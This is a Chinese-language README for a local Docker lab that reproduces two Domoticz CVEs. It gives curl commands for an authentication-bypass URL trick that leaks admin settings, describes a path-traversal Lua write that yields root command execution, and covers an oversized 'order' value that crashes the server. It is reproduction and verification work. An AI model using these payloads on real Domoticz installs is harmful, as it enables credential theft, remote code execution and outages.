# Domoticz 2026.3 —— 复现镜像 + CVE-2026-157061 复现交付

本目录是交付根目录：一个 Domoticz **2026.3** 复现镜像（`role=repro`，单容器内并排跑 2026.3 与
2026.4 两个实例），以及 CVE-2026-157061（CWE-287 认证绕过：libwebem 对「免登录命令」的判断读的是
原始 URI 子串，而 `main/WebServer.cpp` 的 `GetJSonPage()` 按解析后的参数分发；在第一个查询参数里放
`x=?param=logincheck` 就能让匿名请求命中白名单前缀 `logincheck`，实际却分发到 `getsettings` /
`gethardware` / `events` 等本应登录的 JSON API 命令；2026.3 里这些命令没有 `session.rights` 检查，
`events&evparam=create` 的事件名又不滤 `../`，于是可以把 Lua 脚本写到 `scripts/lua/` 下由经典 Lua
引擎每分钟执行，命令输出经 `print` 进服务器日志再由 `getlog` 读回，形成认证绕过 → 信息泄露 → RCE 链）
的 PoC、抓包证据与复现报告。

外加通过 NVD/CVE.org 关键词扩展（`domoticz`）选出的 1 条同产品候选
**CVE-2026-71994**（`getdevices` 的 `order` 参数栈溢出 `CWebServer::GetJSonDevices()` 的
`char szOrderBy[50]`，认证用户可崩溃 Domoticz 进程；修复是 commit `f264540`，2026.4 发布版仍受影响，
所以这一条没有修复版对照）的 PoC、PCAP 与报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-157061.md`、`REPORT-CVE-2026-71994.md`（扩展候选）
- PoC：`poc/cve-2026-157061.py`、`poc/cve-2026-71994.py`
- 证据：`evidence/CVE-2026-157061.pcap`、`evidence/CVE-2026-71994.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-157061-nvd-candidates.md`（命中 10：可选 9、已选 1、已复现 1）

## 镜像

- 交付镜像 tag：`domoticz:2026.3`（镜像内并排包含 2026.3 与 2026.4 两个版本）
- 交付 tar：项目根 `*.tar`（`tar_bytes` / `tar_sha256` 以 `MANIFEST.json` 为准；导入后 `sha256sum *.tar` 对照）
- 构建（全部从上游源码真实编译，未使用官方 Docker Hub 镜像）：
  - `debian:bookworm-slim` + 编译依赖；源码 = GitHub 归档 tarball
    `domoticz/domoticz` tag **2026.3**（受影响）与 tag **2026.4**（修复版对照），
    子模块按各自 tag 的 gitlink 固定：`extern/libwebem`（2026.3 = `9126af0c…`，2026.4 = `dde28f23…`）、
    `extern/jsoncpp`（`89e2973c…`）、`extern/minizip`（`aee7fbd…`）、`extern/jwtcpp`（`3e037df…`）；
    系统 `libsqlite3-dev`、`liblua5.3-dev`、`libmosquitto-dev`、`libssl-dev`、`libcurl4-openssl-dev`、
    `libboost-thread-dev`、`zlib1g-dev`。
  - cmake 选项：`-DCMAKE_BUILD_TYPE=Release -DBUILD_MASTER=ON -DUSE_PYTHON=NO -DWITH_LIBUSB=NO
    -DINCLUDE_LINUX_I2C=NO -DINCLUDE_SPI=NO -DUSE_BUILTIN_SQLITE=NO`（其余内置 jsoncpp/minizip/jwt-cpp）。
  - 安装路径：`/opt/domoticz-2026.3`（**受影响**）、`/opt/domoticz-2026.4`（**上游修复版，对照**）。
  - 构建文件（Dockerfile / build-domoticz.sh / entrypoint.sh / 源码 tarball 校验和）已归档到兄弟目录
    `domoticz_2026.3_build/`（不在交付目录内）。
- 镜像名与 tar 名不含私有前缀，按原样导入即可。

## 导入镜像

```bash
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^domoticz:2026\.3$' | head -1)
echo "$IMG"                                               # domoticz:2026.3
sha256sum *.tar                                           # 与 MANIFEST.json 的 tar_sha256 对照
docker image inspect domoticz:2026.3 --format '{{.Id}}'   # 与 MANIFEST.json 的 image.digest 对照
```

## 启动

```bash
docker run -d --name domoticz_157061 \
  -p 127.0.0.1:38080:8080 \
  -p 127.0.0.1:38081:8081 \
  domoticz:2026.3
# 首次启动约 15–40 秒：两个实例各先跑一次 bootstrap 建库 → 注入管理员用户与演示配置 → 正式启动
for i in $(seq 1 60); do docker logs domoticz_157061 2>&1 | grep -q 'ready: vulnerable' && break; sleep 2; done
docker logs domoticz_157061 | tail -3
docker port domoticz_157061    # 8080 -> 127.0.0.1:38080, 8081 -> 127.0.0.1:38081
```

（`docker run -P` 也可以，但**每次重新运行随机端口都不同**，必须用 `docker port <容器名>` 现查；
`-P` 会把端口发布到宿主所有接口，见下面安全提示。）

容器内端口：

| 端口 | 作用 |
|---|---|
| 8080 | **Domoticz 2026.3**（受影响；PoC 的 `--target`） |
| 8081 | **Domoticz 2026.4**（上游修复版，同配置对照；PoC 的 `--fixed-target`） |

两个实例配置相同、各自独立数据库（`/var/lib/domoticz-2026.3/domoticz.db`、`/var/lib/domoticz-2026.4/domoticz.db`），
都在**开启认证**的状态下运行（`/usr/local/bin/entrypoint.sh` 首次启动时写入）：

- 管理员用户 `admin` / 口令 `DzRepro!2026`（Domoticz `Users` 表存 `base64(username)` + `md5(password)`，
  权限 `Rights=2` 管理员）。可用环境变量 `DOMOTICZ_ADMIN_USER` / `DOMOTICZ_ADMIN_PASSWORD` 覆盖
  （**只在数据库尚未创建时生效**，即全新容器第一次启动）。
- `WebLocalNetworks=127.0.0.1;::1`（只有容器内 loopback 是「受信网络」，从宿主机经 docker 网桥进来的
  请求一律需要认证；不要改成 `0.0.0.0/0`，否则整条链的前提就没了）。
- 演示用凭据类配置：`EmailUsername`/`EmailPassword`（base64）、`EmailServer`/`EmailPort`、
  `PushoverAPI`、`PushbulletAPI`、`ProwlAPI`、`SecPassword`（md5）——目的是让 `getsettings` 被绕过时
  能直接看到「本应只有管理员可见的敏感配置」。

**安全提示**：默认口令是实验用弱口令，镜像仅用于本地复现；**不要**发布到公网或不可信网络。
默认不要用 `-P`（会发布到宿主所有接口）；本 README 示例都绑定 `127.0.0.1`。

## 一键验证

```bash
# 1) 服务存活（2026.3 / 2026.4 的 getversion 是免登录白名单命令，均返回 200 + status OK）
curl -s --noproxy '*' "http://127.0.0.1:38080/json.htm?type=command&param=getversion"; echo
curl -s --noproxy '*' "http://127.0.0.1:38081/json.htm?type=command&param=getversion"; echo

# 2) 对照：匿名请求本应被拒（401）
curl -s --noproxy '*' -o /dev/null -w '2026.3 anon getsettings -> %{http_code}\n' \
  "http://127.0.0.1:38080/json.htm?type=command&param=getsettings"   # 401
curl -s --noproxy '*' -o /dev/null -w '2026.4 anon getsettings -> %{http_code}\n' \
  "http://127.0.0.1:38081/json.htm?type=command&param=getsettings"   # 401

# 3) 触发：第一个查询参数里放绕过标记，注意 '?' 和 '=' 要字面量（curl 默认会保留）
curl -s --noproxy '*' "http://127.0.0.1:38080/json.htm?x=?param=logincheck&type=command&param=getsettings" | head -c 400; echo
#   -> 2026.3 返回 200 + {"status":"OK","title":"settings", ..., "EmailUsername":..., "EmailPassword":..., "PushoverAPI":...}
curl -s --noproxy '*' -o /dev/null -w '2026.4 same bypass -> %{http_code}\n' \
  "http://127.0.0.1:38081/json.htm?x=?param=logincheck&type=command&param=getsettings"   # 401
```

完整复现（含 `events` 路径穿越写 Lua 并执行 `id; hostname`、读 `getlog` 回显、2026.4 对照）：

```bash
python3 poc/cve-2026-157061.py --target http://127.0.0.1:38080 --fixed-target http://127.0.0.1:38081
# 末行应为：REPRO_VERDICT: PASS ...
```

一体化抓包 + nonce 绑定 + 校验（需要 dumpcap/tshark，见插件 preflight；把 `$KIT` 换成你的 kit 目录）：

```bash
DOMOTICZ_FIXED_TARGET=http://127.0.0.1:38081 \
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-157061.py \
  --project "$PWD" --target http://127.0.0.1:38080 --cve CVE-2026-157061 \
  --capture-filter "tcp port 38080 or tcp port 38081" --iface any \
  --timeout 200 --update-manifest --force
# 末行：REPRO_VERIFY: PASS
```

PoC 说明：

- `--fixed-target` 也可以不清，此时跳过 2026.4 对照（`repro-verify.sh` 只向 PoC 传 `--target`，所以用
  环境变量 `DOMOTICZ_FIXED_TARGET` 传对照地址；PoC 也会从 `DOMOTICZ_ADMIN_USER` / `DOMOTICZ_ADMIN_PASSWORD`
  读登录口令，默认 `admin` / `DzRepro!2026`）。
- 抓包过滤器同时覆盖 38080（2026.3）与 38081（2026.4 对照），**同一份 PCAP 里既有触发流量也有修复版对照流量**；
  所有请求都带 `X-Repro-Nonce: <REPRO_NONCE>`。
- 命令执行阶段默认只跑只读命令 `id; echo DZR_RCE_OK_<rand>; hostname`；**事件脚本每分钟整点触发一次**
  （经典 Lua 引擎的 `ProcessMinute`），所以 RCE 阶段需要等最多约 80 秒，`--timeout` 不要低于 180。
  PoC 结束时会用 `evparam=delete` 删除事件并回读事件列表确认无残留；Lua 脚本自身也会 `os.remove`。
- 副作用：创建/删除事件时 `LoadEvents()` 会重建 `scripts/dzVents/generated_scripts/`（产品正常保存流程）；
  目标日志多出 `LUA: DZRPROBE_*` 行（`getlog` 只读，远程删不掉）。
- PoC 需要能登录 `admin / DzRepro!2026` 拿已认证会话，用它读 `getversion` 证明实例版本确实是 2026.3 / 2026.4。

## 扩展候选 CVE-2026-71994（同镜像）

扩展检索（NVD API + CVE.org，关键词 `domoticz`）命中 10 条、已选 1 条并已复现：**CVE-2026-71994**
（`getdevices` 的 `order` 参数栈溢出：`char szOrderBy[50]` + `sprintf`，认证用户可崩溃 Domoticz 进程；
修复是 commit `f264540`，**2026.4 发布版仍受影响**——这个候选没有修复版对照）。

```bash
python3 poc/cve-2026-71994.py --target http://127.0.0.1:38080
# 末行应为：REPRO_VERDICT: PASS ...（对照 order=Name / order=<20 个 A> 均 200；order=<2000 个 A> 后连接被断开、
# 后续 getversion 收到 RST，进程日志 fatal signal 11；容器会因此退出（exit 1））
```

**注意**：这个 PoC 会把 2026.3 实例打崩，entrypoint 随之停掉 2026.4 实例并使容器退出（exit 1，属预期）。
重新验证请 `docker start domoticz-repro`（复用已有数据库，约 2 秒就绪）或重新 `docker run`。
详细证据见 `REPORT-CVE-2026-71994.md`。

## 已知现象

- 首次启动约 15–40 秒：每个实例先以 loopback 端口跑一次 bootstrap 建 `domoticz.db`，停掉、用 sqlite3
  注入管理员用户和演示配置，再重新起在 8080/8081。日志出现
  `[entrypoint] ready: vulnerable=:8080 fixed=:8081` 后即可用。
- 容器重启会复用容器内已建好的数据库（注入是幂等的：有活动管理员就改写口令）；想回到干净状态请
  `docker rm -f` 后重新 `docker run`。
- 2026.3 与 2026.4 两个实例写各自的日志文件 `/var/lib/domoticz-2026.3/domoticz.log`、
  `/var/lib/domoticz-2026.4/domoticz.log`，容器 stdout 只有 entrypoint 的几行提示。
- RCE 阶段等整分钟：如果你在整分钟前刚好跑完 create，可能 5 秒就出结果；否则等 ~60–75 秒。PoC 用
  `getlog&loglevel=268435455` 每 5 秒轮询一次，`--wait` 默认 100 秒。
- `getlog` 输出没有 lastlogtime 过滤，日志会一次返回全部（本环境日志很短，几十 KB 以内）。
- 2026.3 的 `getsettings` 在匿名（绕过）状态下也会返回 `"WebLocalNetworks":"127.0.0.1;::1"`，
  以及上面注入的演示凭据；这些是镜像里预置的假数据，不是真实凭据。
- `domoticz -version` 等命令行工具不在 PATH 里，二进制在 `/opt/domoticz-2026.3/domoticz`、
  `/opt/domoticz-2026.4/domoticz`；`BUILD_MASTER=ON` 编译，版本串不带 build 号（`2026.3` / `2026.4`）。

## 本环境不展示什么（边界）

- 只验证上游标签 2026.3 与 2026.4；介于两者之间的 beta 构建、更早的 2026.1/2026.2 没有单独构建和验证
  （公告说「2026.3 and earlier」，源码层面同一处 `CheckAuthByPass` 逻辑，但本环境只实测了 2026.3）。
- 只测 HTTP 明文端口（`-www`）；HTTPS（`-sslwww`）、反向代理后的 X-Forwarded-For 路径未测。
- 只演示了 `getsettings` / `gethardware` / `events`（create/list/delete）/ `getlog` 这几个命令的绕过；
  其他未列为白名单的命令是否也能经同一手法绕过、以及绕过后的具体越权面，没有穷举。
- Lua 执行链走的是经典 Lua 引擎（`scripts/lua/*_time_*.lua`，每分钟一次）；`-DUSE_PYTHON=NO` 编译，
  所以没有 Python 事件引擎（Python 插件/脚本路径未测）。
- 没有实际接入任何硬件/设备（Z-Wave/Zigbee 等），`gethardware` 基本是空列表；RCE 证据是
  `id; echo DZR_RCE_OK_<rand>; hostname` 的回显（`uid=…` + 容器 hostname）。
- 2026.3 与 2026.4 在同一容器内并排、各用独立数据库；真实部署通常只跑一个版本。
- 镜像为 `role=repro`（普通应用镜像），不是固件/整机仿真镜像；没有用 qemu 之类。
- 扩展检索（`docs/CVE-2026-157061-nvd-candidates.md`）命中 10 条、可选 9 条、已选 1 条（CVE-2026-71994，已复现 PASS）；
  其余 8 条的跳过原因（`version-mismatch` / `av-not-network` / `other-product`）见候选文档。

## 交付文件清单

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（schema=1）：镜像 digest、tar 校验和、CVE 条目、nonce、PCAP 绑定 |
| `REPORT-CVE-2026-157061.md` | 种子 CVE 复现报告（结论、前置条件、环境、步骤、PCAP 逐请求摘要、边界） |
| `REPORT-CVE-2026-71994.md` | 扩展候选复现报告（`getdevices` order 栈溢出） |
| `poc/cve-2026-157061.py` / `poc/cve-2026-71994.py` | PoC（自包含，可重复运行，末行 `REPRO_VERDICT`） |
| `evidence/CVE-2026-157061.pcap` / `evidence/CVE-2026-71994.pcap` | 真实抓包（见 `SHA256SUMS` / `MAP.tsv`） |
| `evidence/SHA256SUMS` / `evidence/MAP.tsv` | PCAP 校验和与抓包溯源 |
| `docs/CVE-2026-157061-nvd-candidates.md` | NVD / CVE.org 关键词扩展检索结果 |
| `*.tar` | 镜像交付 tar（`docker load -i` 导入） |

## STATUS

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-157061 | PASS | 291 | evidence/CVE-2026-157061.pcap | poc/cve-2026-157061.py | REPORT-CVE-2026-157061.md | 2026.3: 匿名 GET /json.htm?type=command&param=getsettings -> 401；首参加绕过标记 x=?param=logincheck 后同请求 -> 200 返回 settings（8 个敏感键 EmailUsername/EmailPassword/EmailServer/EmailPort/PushoverAPI/PushbulletAPI/ProwlAPI/SecPassword），gethardware 亦 200；events evparam=create 以 name=../../lua/dzr_time_<r> 穿越写入 scripts/lua，整分钟由经典 Lua 引擎执行，getlog 回显 uid=0(root) gid=0(root) 与容器 hostname，事件已删除无残留；同请求打 2026.4 对照实例全部 401 |
| CVE-2026-71994 | PASS | 54 | evidence/CVE-2026-71994.pcap | poc/cve-2026-71994.py | REPORT-CVE-2026-71994.md | 认证 admin 会话下 GET getdevices&order=Name -> 200 Devices、order=<20 个 A> -> 200；order=<2000 个 A> 溢出 char szOrderBy[50] 后连接被断开（RemoteDisconnected），随后 getversion 连接被拒（Connection reset by peer），Domoticz 2026.3 进程崩溃；两个对照请求的正常响应在 PCAP 中 |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
